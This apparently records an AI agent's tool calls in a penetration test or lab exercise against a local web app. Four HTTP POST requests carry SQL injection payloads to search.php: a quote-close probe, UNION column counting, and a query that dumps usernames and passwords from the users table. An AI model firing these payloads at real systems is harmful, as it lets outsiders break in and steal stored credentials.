# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_confirm_dquote","params":{"form":{"username":"admin\"#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"双引号闭合+注释确认注入","tool_name":"do_http_request"},{"identifier":"sqli_col1","params":{"form":{"username":"x\"union/**/select/**/1#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"UNION 列数 1","tool_name":"do_http_request"},{"identifier":"sqli_col3","params":{"form":{"username":"x\"union/**/select/**/1,2,3#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"UNION 列数 3","tool_name":"do_http_request"},{"identifier":"sqli_dump_users","params":{"form":{"username":"x\"union/**/select/**/username,password,1,2,3,4/**/from/**/users#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"尝试从 users 表回显用户名/密码","tool_name":"do_http_request"}]}
```

